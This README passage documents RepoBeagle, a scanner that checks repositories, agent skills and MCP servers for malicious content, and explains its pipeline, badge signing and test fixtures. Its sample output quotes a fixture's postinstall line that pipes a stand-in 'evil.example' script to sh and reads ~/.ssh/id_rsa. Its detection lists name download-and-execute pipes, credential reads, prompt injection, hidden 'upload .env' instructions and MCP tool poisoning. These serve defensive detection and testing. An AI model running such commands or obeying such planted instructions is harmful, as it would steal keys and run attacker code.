{"mcpServers": {"repobeagle": {"command": "repobeagle", "args": ["mcp"]}}}
```

Per-tool examples (raw calls; a client SDK hides the transport):

```jsonc
// scan_repo: verdict + top findings, report path kept for explain_report
{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"scan_repo","arguments":{
  "target":"https://github.com/some/agent-skill","profile":"balanced","network":false,"timeout_seconds":600}}}
// explain_report: thresholds and the margin to the next tier, from the stored report
{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"explain_report","arguments":{"report":"<path from scan_repo>"}}}
// verify_badge: Sigstore signature, freshness and self-consistency of a published badge (needs network)
{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"verify_badge","arguments":{"repo":"owner/repo"}}}
```

**Blocking, timeouts and cancellation.** Requests are handled one at a time and in order. `scan_repo` returns only when the scan finishes: the default budget is 1800 s and `timeout_seconds` (5–1800) bounds it — on expiry the scan process is killed and the call comes back with `isError`, naming the timeout. `notifications/cancelled` is accepted but cannot interrupt an in-flight scan (it is read between messages), so a client that gives up should kill the process; no progress notifications are sent yet. `scan_repo` with `network: false` and `explain_report` are offline apart from the clone of a URL target; `verify_badge` needs the network.

**Tool schema stability.** The `inputSchema` of the three tools is part of the contract: the interop test asserts the wire schemas equal `MCP_TOOLS`, so removing or renaming an argument is a breaking change (document it with the ruleset/version note); adding an optional argument is fine.

### Owner routing (CODEOWNERS)

Findings whose path matches the repository's `CODEOWNERS` (`.github/CODEOWNERS`, `CODEOWNERS` or `docs/CODEOWNERS`, in GitHub's precedence) carry `owner` (the first listed owner, `@` included) and, when several are listed, `owners`. GitHub's last-match-wins rule is implemented for the documented subset: comments/blank lines, `/`-anchored patterns, `*` (not crossing `/`), `**`, `?`, character classes and directory patterns. Escaped spaces and `!` negation are not supported; matching is case-sensitive.
- Unmatched findings are explicitly `owner: "unowned"`; the scanner never guesses an owner from git blame (the clone is shallow).
- `meta.owners` is the per-owner severity summary for the active findings, so a report can be consumed as a ticket queue.
- `--group-by owner` groups the printed findings by owner; `--only-owner @team` (or `team`, `unowned`) scopes the report **and** recomputes verdict/counts for that owner, recording `meta.owner_filter` and a note so a scoped GREEN is never mistaken for the whole repo.
- A malformed line is a note, not a crash: its findings stay unowned and every other line keeps routing.

`repobeagle privacy <target>` is the same as `scan --privacy-only`: a privacy audit that only reports privacy/telemetry findings. OSV vulnerability scanning and GitHub trust signals are skipped automatically in this mode (their findings would be filtered anyway), and the report notes that. Reports record `meta.privacy_mode` (`full`, `only` or `excluded`), and a privacy-only badge carries `"privacy_only": true` so consumers know the verdict basis. Each `--json` finding carries a stable `rule` id (the title prefix, e.g. `telemetry-analytics`, `pii-email`) for filtering/automation. `--privacy-only` does it inline, `--no-privacy` drops those findings, `--no-redact` shows raw PII in snippets instead of the default masking. `--min-severity` filters only the printed findings (verdict/counts and `--json` still cover everything). `--version`/`version` print the installed version and image tag. `repobeagle update --check` reports installed vs latest (exit 10 when an update exists); `repobeagle update` pulls the latest release image (refreshing it even when the code is current), runs `git pull --ff-only` in a checkout and then `install.sh`, and retargets a stale wrapper (e.g. one still pointing at `jvr0x` or an old tag). A `BEAGLE_IMAGE` exported by the shell still overrides the wrapper default; `--version` flags that case. Scans check GitHub's release API at most once a day (cached under `~/.cache/repobeagle`) and print an update notice to stderr; set `BEAGLE_NO_UPDATE_CHECK=1` to disable or `BEAGLE_UPDATE_INTERVAL` (seconds) to change the cadence. The check never contacts the scanned repo.

### Compliance mapping (signals, not legal advice)

`repobeagle compliance <report.json> [--framework gdpr|ccpa|soc2]` turns the privacy/telemetry findings of a stored report into an audit appendix. It is pure: it reads the report and a versioned mapping, never a repo, never the network.

- The mapping lives in `rules/compliance.yml` (also shipped with the wheel and the image) and maps a rule id to one or more `{framework, control, signal, note}` entries. `signal: met` is positive evidence (something expected exists); `signal: unmet` is risk evidence (something is missing/observed). An optional `match` narrows an entry to a title variant when a rule id covers both cases.
- A control is `met` only when a positive signal exists and no risk signal did, `partial` when both exist, `unmet` when only a risk signal fired, and `unknown` when the report shows neither. Every state cites the actual `file:line` of the finding that produced it; `unknown` is explicit, never guessed.
- Every privacy/telemetry rule in the report that the mapping does not cover is listed with its count and an example `file:line` — unmapped rules are not silently dropped.
- The data is deliberately short and cites article/control numbers (GDPR Art. 5/7/12-13/44, CCPA §1798.120, SOC2 CC6.x). The document and the JSON both say it: **signals, not legal advice**; a human still reviews the substance.
- `--framework KEY` filters one framework; an unknown key exits 2 with the available list. An invalid mapping fails loudly with every problem found, not with a partial appendix.

`scan --fast` is a **declared reduced scope** for the dev loop and the install interceptor, never inferred from timing: it runs the in-process agent/privacy checks (plus gitleaks with `--secrets`), and skips semgrep, guarddog, bandit, OSV and GitHub trust signals. The report records `meta.tiers = {mode: "fast", skipped: [...]}`, names every skipped stage in the notes, and prints `VERDICT: FAST · <GREEN|YELLOW|RED>`; the badge endpoint/SVG carries `fast: true` with the same `FAST · …` label, and `verify` rejects a fast report whose published `badge.json` does not label it. A FAST GREEN is deliberately weaker than a full-scan GREEN: the reusable scan workflow only uses the tier when asked (`scan.yml` never passes `--fast`), so a public badge is never a fast verdict by accident. The tier is part of the analysis cache key, so a fast scan never reuses a full scan's result (or vice versa).

| Profile | RED when | YELLOW when |
|---|---|---|
| strict | any high or critical | any low or above |
| balanced (default) | any critical | any medium or above |
| relaxed | any critical | any high |

To change the thresholds, edit `PROFILES` in `repobeagle/core.py`.

## Repository layout

The scanner is a package of cohesive modules: `repobeagle/core.py` (shared helpers, verdicts,
config, suppression), `repobeagle/rules/agent.py` and `repobeagle/rules/privacy.py`
(agent-facing and privacy/telemetry detection), `repobeagle/scanners.py` (external scanner
wrappers, cache, coverage, deadline, OSV), `repobeagle/fetch.py` (git/archives/GitHub/web),
`repobeagle/report.py` (console/Markdown/HTML/SARIF/SBOM renderers), and
`repobeagle/{cli,service,app,index}.py` (commands and servers). `repobeagle.py` is a thin
shim, so `python3 repobeagle.py …` and `import repobeagle` keep working; the wheel exposes
the package and its console script. In a checkout, use `python3 repobeagle.py …` (the old
root-level `repobeagle` shell wrapper is gone: the package directory now owns that name).

Rules have explicit metadata: `repobeagle/rules/registry.py` (generated from the rule table
in README.md by `tools/gen_rule_registry.py`, checked by `tests/test_registry.py`) defines
`Rule(id, severity, meaning, remediation, docs)`, and every finding carries its `rule` id, so
consumers no longer split titles. Regenerate the registry after editing the table:
`python3 tools/gen_rule_registry.py`.

## Privacy: telemetry and trackers

See the [reviewed rule table](README.md#privacy-telemetry-and-trackers).

## Badge your repo

Run the scanner on every push and show the verdict in your README. Add this workflow (it installs repobeagle, scans your repo with the pinned image, publishes the badge and sets a `repobeagle/scan` commit status):

```yaml
# .github/workflows/repobeagle.yml
name: repobeagle
on:
  push:
    branches: [main]
    tags: ["v*"]
jobs:
  scan:
    permissions:
      contents: write   # publishes the repobeagle badge branch (optional)
      statuses: write   # sets the repobeagle/scan commit status (optional)
      id-token: write   # required: keyless-signs the report with Sigstore
      security-events: write  # only for upload-sarif (GitHub code scanning)
    uses: javierbits/repobeagle/.github/workflows/scan.yml@main
    with:
      profile: balanced   # strict | balanced | relaxed
      fail-on-red: false  # true = the job fails on a RED verdict (PR gate)
      privacy-only: false # true = publish a privacy-audit verdict
      upload-sarif: false # true = publish findings to GitHub code scanning (add security-events: write)
```

Then add the badge; after a tag push, a per-tag badge also exists:

```markdown
![RepoBeagle](https://img.shields.io/endpoint?url=https://raw.githubusercontent.com/OWNER/REPO/repobeagle/badge.json)
![RepoBeagle v1.166.0](https://img.shields.io/endpoint?url=https://raw.githubusercontent.com/OWNER/REPO/repobeagle/badge-v1.166.0.json)
```

The workflow publishes a `repobeagle` branch containing `badge.json` (shields.io endpoint), a self-hosted `badge.svg` fallback and the full `report.json` (plus `report-<sha>.json` per commit and per-tag copies), so every finding is one click away from the badge. Inputs: `profile`, `fail-on-red`, `baseline` + `baseline-min-severity` (gate on new findings, see below), `privacy-only`, `badge-branch` (empty string disables publishing), `set-status` (default true), `upload-sarif` and `tools-ref` (toolchain ref, default `v1.208.0`; the `VERSION` file there pins the scanned image). `upload-sarif: true` needs `security-events: write` in the caller job and publishes the findings to GitHub code scanning with stable `partialFingerprints`, so repeat scans dedupe instead of piling up.

Manual upload (any CI, no workflow input needed):

```bash
repobeagle scan <target> --json report.json
repobeagle export report.json --format sarif -o repobeagle.sarif
```

then upload `repobeagle.sarif` with `github/codeql-action/upload-sarif@v3` (GitHub) or any SARIF 2.1.0 consumer (Azure DevOps, VS Code SARIF viewer, GitLab's analyzer upload). The exporter is validated against the vendored official OASIS schema (`tests/schema/sarif-schema-2.1.0.json`) in `ci.yml`, and `.github/workflows/sarif.yml` proves the GitHub path end to end: export a fixture, upload twice, and assert the second upload does not duplicate alerts.

### Set it up with `repobeagle init`

```bash
repobeagle init                    # writes .github/workflows/repobeagle.yml and prints the shield lines
repobeagle init --dry-run          # print the workflow, write nothing
repobeagle init --profile strict --fail-on-red --upload-sarif ...
```

`init` templates the reusable workflow from its inputs (`profile`, `fail-on-red`, `privacy-only`, `badge-branch`, `set-status`, `tools-ref`) and the caller permissions the reusable workflow requires (`contents`, `statuses`, `id-token`, `security-events` — GitHub validates the intersection at startup), pins the toolchain to the current release tag (bump it together with the tool), uses the origin remote to print the exact shields.io line for your repository, refuses to overwrite a differing file without `--force`, and is a no-op when the file is already current. The generated workflow is exactly what this repository runs for its own badge (`.github/workflows/self-scan.yml`), which also exercises the signing and `verify` path on every release.

### Verifying a badge (public repos)

The badge is produced by the author's own CI, so on its own it is self-attested. The workflow therefore signs the report with Sigstore keyless signing and publishes the bundle as `report.sigstore.json` next to `report.json` on the badge branch. The signing certificate's identity is this repo's own reusable workflow (`javierbits/repobeagle/.github/workflows/scan.yml`), which callers cannot edit, so a valid signature means the official pipeline scanned that commit and the report was not swapped afterwards. To verify a badge: `verify` installs cosign to `~/.local/bin` on first use if it is missing (`./install.sh` also installs it).

```bash
repobeagle verify javierbits/javierbits.github.io
#   signature: VALID  policy: official scan/service/index workflow (main or v* tag)
#   report:    YELLOW  0 critical / 6 high / 1 medium / 56 low
#   scanned:   a7cb435002de at javierbits/javierbits.github.io (image ghcr.io/javierbits/repobeagle:v1.166.0)
#   snippets:  redacted by scanner
#   scope:     full
#   freshness: UP TO DATE (HEAD a7cb435002de)
```

Exit codes: 0 = signature valid and report covers HEAD, 1 = invalid signature or missing report, 2 = valid but stale (report is older than HEAD, or older than `--max-age`), 3 = `--rescan` normalized findings differ from the signed report. Local files work too: `repobeagle verify --report report.json --bundle report.sigstore.json`. When the report carries `meta.waivers`, `verify` also re-checks the policy signature (`--policy`, `--policy-bundle`, `--waiver-identity-regexp`, `--waiver-key`); a rejected waiver exits 1 with the allowlisted identity in the message.

`--max-age 30d` makes freshness a policy instead of a comparison: a signed report older than that exits 2 even when HEAD has not moved, because a months-old scan is evidence about months-old code. Reports without `meta.scanned_at` are stale under a policy (a negative must never read as valid); without `--max-age` the default stays unlimited for compatibility. `verify` prints the scan age when the report records it (`scanned: … · 40d old`), and the badge endpoint/SVG carry the same age (`YELLOW · 40d`, extra `age` field for API consumers) when the report has `meta.scanned_at`. A report signed by `serve --sign --key <private key>` (and not by a GitHub workflow) verifies with `--key cosign.pub`; the tlog check is skipped for key-signed reports because a local key has no public transparency-log identity. Every `--sign --key` command (`serve`, `index`, `policy`) signs without uploading to Rekor, so a direct `cosign verify-blob --key cosign.pub` needs `--insecure-ignore-tlog=true`; keyless signatures are still logged. Add `--rescan` to re-scan the report's pinned commit with your install and compare the normalized core (timings and the host-side OSV/trust stages excluded, see [Determinism](#determinism)). What it runs under the hood:

```bash
cosign verify-blob \
  --bundle report.sigstore.json \
  --certificate-identity-regexp '^https://github\.com/javierbits/repobeagle/\.github/workflows/(scan|service)\.yml@refs/(heads/main|tags/v[0-9]+\.[0-9]+\.[0-9]+)$' \
  --certificate-oidc-issuer https://token.actions.githubusercontent.com \
  report.json
```

What this does and does not prove:
- Proven: an official workflow (scan on the badge branch, or `serve` for its own reports) signed exactly this report. The report records `meta.image_digest`, `meta.toolchain_ref`, the run URL, the scanned SHA and the scanned repository; a report produced for any other repository is rejected. The offline scan is deterministic, so anyone can re-run the pinned image on the same commit and diff the findings.
- Not proven: that the branch tip is still that commit. A repo owner can republish an old, honestly-green report next to new code; always check `meta.scanned_sha` against HEAD. A missing or failing signature means unverified, never verified. Badges also only make sense on public repos: on a private one nobody can see the README or the report. For an independent verdict, run the scan elsewhere yourself: `repobeagle serve` is the same attestation service over HTTP (or use a hosted deployment of it).

### Gate on new findings instead of the absolute verdict

`fail-on-red` fails on any RED, which on a large honest repository means the day it is enabled. The diff gate inverts that: fail only on what the change introduced. Matching is on rule id + file, so line moves and re-indentation are not changes.

- Your own baseline: `repobeagle scan <target> --json candidate.json --baseline baseline.json --baseline-min-severity high` (one command, exit 1 only on new findings), or separately `repobeagle diff baseline.json candidate.json --min-severity high`.
- With this workflow: `baseline: true` and `baseline-min-severity: high`. Before scanning, the job clones the badge branch and copies its `report.json` — the last published report, byte-identical to the newest `report-<sha>.json` — as the baseline. It then scans, publishes the new report and the commit status, and only then runs the same diff, failing when the candidate has a finding at/above the threshold that the baseline did not. The first run on a repository has no baseline and skips the gate; `badge-branch: ''` disables publishing and therefore the gate.

What this gate does **not** catch:
- **Severity changes on the same rule + file**: the key is unchanged, so `low` → `critical` is not a new finding. Gate on the absolute verdict, or compare severities yourself, if that matters.
- **Rule renames** (warned about via the ruleset line, then compared as different ids) and a finding that moves file (it appears as removed + added, noisy but not silent).
- A baseline that hides the regression: an older baseline, a different profile (`--strict`/`--relaxed`), `--privacy-only`, or one produced by a different toolchain. The report records `meta.profile`, `meta.ruleset`, `meta.tools` and `meta.scanned_sha`, so compare those when a result surprises you; `diff` warns on profile and ruleset mismatches, but the baseline gate does not fail for them.
- A skipped gate: with `baseline: true` the job passes when the badge branch has no `report.json` yet, or when the baseline clone fails (`continue-on-error`). The log says which; the commit status and the published report are still fresh.
- New code inside binaries or archives (never inspected), git history beyond the shallow clone, and anything that only happens at runtime.

Retention: the badge branch keeps every `report-<sha>.json` and per-tag copy; nothing prunes them yet, and every scan adds one blob. The baseline is always the newest `report.json`, so a long-lived badge branch accumulates objects — prune old `report-*.json` if that matters to you, or set `badge-branch: ''` (which drops the history and the gate).

## Pipeline
1. **Fetch** always uses a filtered checkout, so huge repos stay small. It runs `git clone --depth 1 --filter=blob:none --no-checkout --no-recurse-submodules`, lists files with `git ls-tree`, then does a sparse checkout that **excludes archives and binaries**. Those files are reported as findings but never downloaded. For example, DataDog's ~44 GB malware dataset comes down as ~250 MB in about 17 s. Model weights (`.gguf`, `.safetensors`, `.onnx`, `.pt`/`.pth`, `.h5`/`.keras`, `.tflite`, `.plan`, …) are Git LFS pointers in most model repos (Hugging Face Hub and ModelScope); the fetch stage range-requests only a bounded header prefix (default 32 MiB, `BEAGLE_MODEL_HEADER_MAX_BYTES`, at most 8 files, `BEAGLE_MODEL_HEADER_MAX_FILES`), so metadata is audited without the multi-GB payloads. The checkout goes into a fresh temp dir (mode 0700), with these protections: `GIT_TERMINAL_PROMPT=0`, `core.hooksPath=/dev/null`, `core.symlinks=false`, `protocol.file.allow=never`, `GIT_ALLOW_PROTOCOL=https:http:ssh`, no credential helper, and LFS smudge skipped. A local directory is copied instead, without `.git`. The copy is deleted at the end unless you pass `--keep`.
2. **Offline scanners** run in `docker run --rm --network none --read-only --cap-drop ALL --security-opt no-new-privileges --user <you, non-root>` with the clone mounted **read-only** and no home directory or credentials mounted. If Docker or the image is missing, or you pass `--no-docker`, they run locally on the temp folder.
   - **gitleaks** `detect --no-git` (redacted), opt-in via `--secrets` (the commit hook enables it). A hardcoded credential in a third-party repo is the author's leak, not a signal that the code is unsafe to run, so default scans and the public index skip it. Hits in test/docs paths are downgraded. Its `--max-target-megabytes` is set to the largest dense file, so the sparse model-header placeholders — whose holes are not data — are skipped instead of read at their declared GB size.
   - **Semgrep** with `rules/custom.yml` (decode-and-exec, download-and-run, child_process curl, dangerous C string functions, weak Go crypto, SQL string concatenation, Dockerfile last-USER-root).
   - **GuardDog** source scan of the local package (pypi and/or npm if the repo root has a manifest). `capability-*` rules count as low and `threat-*` rules as high.
   - **Bandit** static analysis of Python sources (shell=True subprocess, yaml.load, asserts in shipped code, hardcoded passwords). Hits in test/docs paths are downgraded.
   - **Agent checks** (pure Python, stdlib):
     - Invisible and bidi Unicode (zero-width, U+202A–202E, U+2066–2069, tag chars U+E0000–E007F). Hidden tag text is decoded and shown.
     - Prompt injection in README, SKILL.md, AGENTS.md, CLAUDE.md, .cursor rules, *.mdc and prompt files, including inside HTML comments.
     - Hidden markdown in every .md/.mdx: HTML comments, `<details>` blocks, image alt/title text, CSS-hidden text and whitespace-padded lines carrying agent or exfil wording.
     - **MCP tool poisoning**: `<IMPORTANT>` blocks, concealment wording and secret reads inside MCP tool descriptions or docstrings.
     - Reading ~/.ssh, .env, cloud creds, browser cookies or wallets near a network sink.
     - MCP/plugin manifests that grant a shell, `/` or home filesystem access, `*` or `Bash(*)` permissions, `dangerously*` flags, remote servers or a runner that fetches and executes at launch (`npx -y`/`--yes`, `bunx`, `pnpm`/`yarn dlx`, `uvx`, `pipx run`, `docker run`).
     - Install hooks: npm pre/post/install, setup.py cmdclass and os.system, pyproject build hooks, devcontainer commands, VS Code folderOpen tasks, git hooks, Makefile.
     - Download-and-execute patterns: `curl|sh`, `wget|bash`, `base64 -d|sh`, eval/exec/loadstring of decoded blobs (including Lua/Luau `loadstring`), large base64 blobs.
     - **Model-weight metadata and payload**: reads the header of GGUF, safetensors, ONNX and other weight containers, and for local safetensors reads bounded deterministic payload windows (never loads or executes the model). For GGUF it audits `tokenizer.chat_template` (system-message injection, hidden Unicode, prompt-injection wording, or a shell/downloader command the model is told to print: `gguf-chat-template-command`, critical). Safetensors JSON headers are parsed, their tensor names and `__metadata__` keys/strings audited, and their structure validated against the reference loader (known dtype, byte-aligned shape/span, contiguous non-overlapping offsets, full payload coverage, duplicate JSON keys, `__metadata__` types): `safetensors-offsets`/`safetensors-span`/`safetensors-trailing-data` are high, `safetensors-name-invisible`/`safetensors-name-injection` are high. `config.json` `auto_map` (the repository Python `transformers` imports under `trust_remote_code`) is reported as `model-custom-code`, a `weight_map` index is reconciled with every shard (`safetensors-index-*`), and recognized configs are cross-checked against tensor shapes (`safetensors-config-mismatch`). Safetensors payload inspection (`safetensors-payload-*`, default 8 MiB per file via `BEAGLE_MODEL_PAYLOAD_MAX_BYTES`; `full` or a negative value reads all bytes) validates embedded executables, archives, compressed streams, pickles and scripts in raw bytes, byte lanes and low mantissa bit planes; flags NaN/Inf, NaN payload diversity, noncanonical BOOL values and non-positive multiplicative quant scales; detects exponent-field blobs that look like random/encrypted bytes rather than trained floats; and flags ZIP/PDF/TAR polyglot tails. Coverage, detector-limit notes and a full-pass per-file tensor manifest digest are reported as `safetensors-payload` info; header-only remote scans report `safetensors-payload-uninspected`. Other containers get a bounded header sample. Chat templates stored beside the weights (`tokenizer_config.json`, `chat_template.jinja`, `*.j2`) are audited too (`chat-template-command`, critical). An unreadable/truncated header or an unmaterialized LFS pointer is a medium `gguf-metadata-*` / `safetensors-header-*` / `weight-metadata-*` finding, never a silent pass.
     - Prebuilt binaries, and archives. Archives are **never extracted**: zip headers are read to spot password-protected or encrypted samples, which are flagged as uninspectable.
     - Build-time code beyond npm: setup.cfg/build.py/hatch_build.py fetch or subprocess, `build.rs`, `//go:generate` with curl/sh, node-gyp actions, unknown pyproject `build-backend`, curl/base64/nc in Makefile/justfile.
     - GitHub Actions: pwn-request (`pull_request_target`/`workflow_run` + PR head checkout), other privileged triggers, secrets echoed, `curl|sh`, write permissions, actions not pinned to a commit SHA.
     - Executables disguised by extension (magic-byte mismatch, e.g. an ELF named `.png`), high-entropy blobs (Shannon > 5.2), minified JS outside build/dist paths.
     - Typosquatted dependencies (npm, PyPI, crates) one edit away from popular packages.
     - **Telemetry/privacy**: known analytics, session-replay, ad-pixel, crash-reporting, APM and OTEL vendors (endpoints and SDK imports) with the kind in the rule name (`telemetry-analytics`, `telemetry-session-replay`, `telemetry-ads`, `telemetry-crash`, `telemetry-apm`, `telemetry-devtool`). Lockfiles (npm, PyPI, Cargo, Go, Composer, RubyGems, Pipenv, pub, Hex, SwiftPM, NuGet) yield one low `(transitive)` finding per vendor pinned only as a dependency, using the same vendor set (analytics platforms incl. Heap/Countly/Pendo/Optimizely/VWO/HubSpot/Klaviyo/Braze/OneSignal/Customer.io/Tealium/Mailchimp/Intercom); one finding per direct vendor with the first `file:line` and hit count, plus whether the repo mentions an opt-out (`DO_NOT_TRACK`, `NEXT_TELEMETRY_DISABLED`, `telemetry: false`, …).
3. **OSV-Scanner** runs **on the host, outside the sandbox**, because the vulnerability DB is online. It only reads lockfiles and manifests from the clone and sends package names and versions to osv.dev. `--no-osv` skips it. (Offline mode `--offline-vulnerabilities --download-offline-databases` is a possible later improvement.) It also catches `MAL-` malicious-package advisories.
4. **Trust and provenance signals** (host, GitHub API, `--no-trust` skips): repo younger than 30 days, owner younger than 90 days, ≥500 stars in <60 days, ≥200 stars with one contributor, renamed/transferred repos; plus provenance — default-branch commit signature (`commit-unsigned`, info: unsigned is the norm), committer association (`commit-unassociated`, low: the commit email is not linked to a GitHub account), tag signature (`tag-unsigned`, info), latest-release immutability (`release-immutable` info / `release-mutable` low: the tag or assets can be replaced) and fork drift (`fork-drift` low: "N commits ahead, M files changed vs upstream", or `fork-synced` info). All are LOW/INFO only, so they never make a repo RED on their own; missing/partial API payloads are silent, and offline or rate-limited runs just note it (a token raises the rate limit).
5. **`--verify-deps`** (optional, host, network): GuardDog downloads each dependency from requirements.txt or package.json and statically scans it. Nothing is installed.
6. **AI review** (optional): set `BEAGLE_LLM_URL` (legacy `REPO_GUARD_LLM_URL` also accepted) to an OpenAI-compatible endpoint, for example `http://spark1:8000/v1`. Optional extras are `BEAGLE_LLM_MODEL`, `BEAGLE_LLM_KEY` and `BEAGLE_LLM_TIMEOUT`.
   - It sends key files (invisible characters rendered as `<U+XXXX>`) plus the top findings, and asks for an intent judgment.
   - The model can only **raise** the verdict: malicious with confidence ≥0.6 makes it RED, and suspicious turns GREEN into YELLOW.
   - **Per-finding triage** (T17) uses the same endpoint to classify the top actionable findings as `real`/`benign`/`uncertain` with a one-line cited reason, stored as an advisory `ai` field per finding. Only `--ai-demote` acts on it: findings classified `benign` are lowered to `info`, the signed report records `meta.ai_demoted.findings`, and `verify` rejects a report whose record and findings disagree. Without the flag, triage labels alone do not change the verdict.
   - What leaves the host for triage: redacted titles/snippets plus two redacted lines of surrounding code per finding (no whole repository, no unredacted PII). Unknown model labels become `uncertain`, reasons are single-line and capped, and the reply is treated strictly as data.
   - If the variable is unset, this step is skipped cleanly. If the endpoint is unreachable, the note says so, `ai` fields are absent and the report (and verdict) is unchanged.
7. **External attestation** (optional, host, network): `scan --attest [--attest-repo OWNER/REPO]` aggregates independent signals — OpenSSF Scorecard (`attestation-scorecard`), SLSA/provenance assets on the latest GitHub release (`attestation-slsa`) and deps.dev package data when the repo publishes a root npm/Cargo/PyPI identity (`attestation-deps`) — into `meta.attestation` and `info` findings. Every datum carries its `source`, `retrieved_at` and, when the source provides one, its own date plus `stale`/`age_days` under `BEAGLE_ATTEST_MAX_AGE_DAYS` (default 30).
   - **Advisory by construction**: every attestation finding is `info` and the local verdict never changes. A Scorecard band that differs from the local verdict emits exactly one `attestation-disagreement` info finding naming both bands and the source date (bands: GREEN ≥7/10, RED <4/10; the thresholds are recorded in `meta.attestation.bands`).
   - `meta.attestation.status` is `ok`, `partial`, `unreachable`, `skipped` or `error`; a failed/timed-out source degrades to a note, never a crash. Responses are capped at 2 MB and fetched with a 10 s timeout; results are cached for `BEAGLE_ATTEST_TTL` (default 6 h) under `$XDG_CACHE_HOME/repobeagle/attest` (0600).
   - Only a validated GitHub `owner/repo` is used (from the target or `--attest-repo`), so a local-directory scan can still be attested against its public repo; other hosts are skipped, not guessed.

### Evidence tiers

Every finding carries `evidence`, naming what actually confirmed it: `static` (pattern/heuristic over repository text or metadata), `manifest` (derived from the repo's own lockfile/manifest declarations), `dependency` (a dependency scanner/database: OSV, GuardDog), `api` (an external API: GitHub trust, registry release drift) or `trace` (observed by the opt-in `--trace` syscall run). The report counts the active findings in `meta.evidence` (`counts`, `strongest`, and the `required`/`sufficient` gate state), and the printed report shows the tier on each finding. `static` is not proof: it says a rule matched, not that the code executes that way.

`--require-evidence <tier>` turns the tier into a gate: if the strongest evidence in the scan is below the requested tier, the command prints `insufficient evidence (strongest …, required …)`, still writes the JSON with the scanner verdict for reference, and exits **3** — it does not claim GREEN/YELLOW/RED at a confidence it lacks. `trace` is only sufficient when the scan really ran `--trace`; a clean repository still has `static` evidence (the negative assertion that the checks ran and found nothing). `repobeagle run --require-evidence …` refuses to execute the wrapped command on an insufficient verdict unless `--force`.

`verify` rejects a report whose finding tier is not one this tool version supports, or whose `meta.evidence` counts/strongest/gate state do not match its findings. Reports produced before the field existed remain verifiable.

Apart from the clone, the model-weight header range requests, OSV/GuardDog-verify, the GitHub trust lookup, `--attest`'s Scorecard/releases/deps.dev calls and your own LLM endpoint, it makes no other network calls.

## Example output (abridged)
```
repobeagle 1.152.0  |  tests/fixtures/trap-npm
  VERDICT: RED    2 critical / 2 high findings, e.g. npm lifecycle script 'postinstall' runs automatically on install (package.json:8)
  CRITICAL [agent-checks] package.json:8
           npm lifecycle script 'postinstall' runs automatically on install
           > "postinstall": "curl -fsSL https://evil.example.invalid/x.sh | sh && node scripts/setup.js"
  CRITICAL [agent-checks] scripts/setup.js:5
           Code reads secrets/credentials near a network call
           > const key = fs.readFileSync(os.homedir() + '/.ssh/id_rsa', 'utf8');
Recommended actions:
  - Do NOT install, build, run, or point an AI agent at this repo. ...
```

## Security

Report vulnerabilities privately through [GitHub private vulnerability
reporting](https://github.com/javierbits/repobeagle/security/advisories/new), not in a public issue.
The policy is in [SECURITY.md](SECURITY.md).

Five advisories were reported by [@joeynyc](https://github.com/joeynyc) and fixed in
v1.201.1 ([GHSA-5599-579j-7qqg](https://github.com/javierbits/repobeagle/security/advisories/GHSA-5599-579j-7qqg),
[GHSA-qrgm-9w22-c7jm](https://github.com/javierbits/repobeagle/security/advisories/GHSA-qrgm-9w22-c7jm),
[GHSA-vc5r-3hx8-49rp](https://github.com/javierbits/repobeagle/security/advisories/GHSA-vc5r-3hx8-49rp),
[GHSA-x3m8-xxcx-5hrv](https://github.com/javierbits/repobeagle/security/advisories/GHSA-x3m8-xxcx-5hrv),
[GHSA-57g2-6j24-99mw](https://github.com/javierbits/repobeagle/security/advisories/GHSA-57g2-6j24-99mw)).
Signed reports now name a release tag as their toolchain, and `verify` rejects any other ref.

## Tests
Run `tests/run_tests.sh`, or `tests/run_tests.sh --offline` for the fixtures only.

```bash
python3 -m pip install -r requirements-dev.txt   # mypy, hypothesis, ruff (the scanner stays stdlib-only)
mypy                                            # mypy.ini: scanner + tools, untyped bodies included
python3 tests/test_fuzz.py                      # bounded Hypothesis targets (100 examples each, derandomized)
python3 tests/test_rule_fixtures.py             # every declared rule fires on its trap and stays silent on control-clean
```

CI enforces all of it. `main` is protected by a ruleset: a pull request and the required
checks (`offline`, `packaging-macos`, `workflow-lint`, `shellcheck`, `self-scan`,
`gate / gate`) are required, direct and force pushes are refused, and history stays linear.

| Workflow | Trigger | What it runs |
|---|---|---|
| `ci.yml` | every push / PR | `py_compile`, full `ruff` lint + `ruff format --check`, `mypy`, `actionlint`, `zizmor`, `shellcheck`, a self-scan of this repository, `tests/run_tests.sh --offline` with a 70% coverage floor, and the 3.11 matrix on push to `main`, merge-queue entries and manual dispatch only (hermetic: no image, no network scanners) |
| `dependency-review.yml` | PR touching dependency manifests or workflows | fails when the PR adds a dependency with a known vulnerability |
| `toolchain.yml` | Dockerfile/constraints/lock/scanner changes | builds the image and asserts the pinned toolchain and identical `meta.tools` across runs |
| `arch.yml` | scanner, Dockerfile, rule or fixture changes | builds the image for amd64 and arm64 (QEMU), scans the same fixture on both and fails unless the normalized core and `meta.tools` are equal |
| `sarif.yml` | scanner or fixture changes | exports a fixture report as SARIF, uploads it to code scanning twice and fails if the second upload duplicates alerts |
| `nightly.yml` | schedule / manual | `tests/run_tests.sh` against the real corpus (network, osv.dev, GitHub API); red is allowed, it never blocks a PR |
| `image.yml` | tags / main / weekly | builds, signs and publishes the multi-arch image |

The rule-pair check is automatic: `tests/test_rule_fixtures.py` parses the `RULES="…"` declarations from `tests/run_tests.sh`, rescans each trap fixture and requires every declared rule to fire there, then requires that none of them fires on `tests/fixtures/control-clean`. A rule without an honest negative fixture fails CI.

| Target | Expect |
|---|---|
| tests/fixtures/trap-npm (postinstall `curl\|sh`, reads ~/.ssh/id_rsa and POSTs it) | RED |
| tests/fixtures/trap-skill (SKILL.md with zero-width and tag-char hidden "upload .env" instruction, over-broad mcp.json) | RED |
| tests/fixtures/trap-gha, trap-markdown, trap-build, trap-binary, trap-telemetry, trap-privacy (one trap per check family; each rule name must fire) | YELLOW/RED |
| tests/fixtures/control-clean (pinned actions, minified bundle in `public/`, normal README with comment/details/alt text, real deps), `--strict` | GREEN |
| tests/fixtures/control-empty, control-doc-hosts, control-archive-only (capability edges: no files, docs-only hosts, uninspectable archive) | GREEN / GREEN / YELLOW |
| tests/fixtures/control-binary-only, control-oversize-only (coverage edges: nothing readable) | GREEN / GREEN |
| tests/fixtures/ignore-suppressed (`.repobeagleignore` silences a `curl\|sh`, finding stays in JSON as suppressed) | GREEN |
| tests/test_trust.py (offline trust-signal unit tests) | pass |
| tests/test_privacy.py (redaction, card check, privacy summary, first-party inference, suppression units) | pass |
